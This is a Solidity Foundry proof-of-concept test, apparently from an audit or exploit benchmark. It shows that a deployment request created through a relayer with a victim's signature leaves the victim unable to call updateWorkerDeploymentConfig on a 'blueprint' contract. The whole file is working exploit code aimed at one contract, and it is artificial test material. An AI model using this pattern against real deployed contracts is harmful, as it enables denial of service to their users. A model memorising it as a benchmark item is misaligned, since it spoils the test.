// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_293_L02_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xBEEF);
    address internal constant RELAYER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));

        address signer = vm.addr(0xA11CE);
        _controlUpdate(signer);
        _attackWithSig(signer);
    }

    function _controlUpdate(address signer) private {
        bytes32 pid = keccak256("control-project");
        string memory proposal = "proposal";
        string memory url = "url";

        vm.prank(signer);
        bytes32 req = blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken));

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, req);

        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            pid,
            req,
            "updated"
        );

        vm.prank(signer);
        bool okBefore = _probe("updateWorkerDeploymentConfig", address(blueprint), data);
        assertTrue(okBefore, "control update failed");
    }

    function _attackWithSig(address signer) private {
        bytes32 pid = keccak256("sig-project");
        string memory proposal = "proposal";
        string memory url = "url";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        uint256 pk = 0xA11CE;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(RELAYER);
        bytes32 req = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
        assertTrue(req != bytes32(0), "no request");

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, req);

        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            pid,
            req,
            "updated"
        );

        vm.prank(signer);
        bool okAfter = _probe("updateWorkerDeploymentConfig", address(blueprint), data);
        assertFalse(okAfter, "operation still works");
    }
}
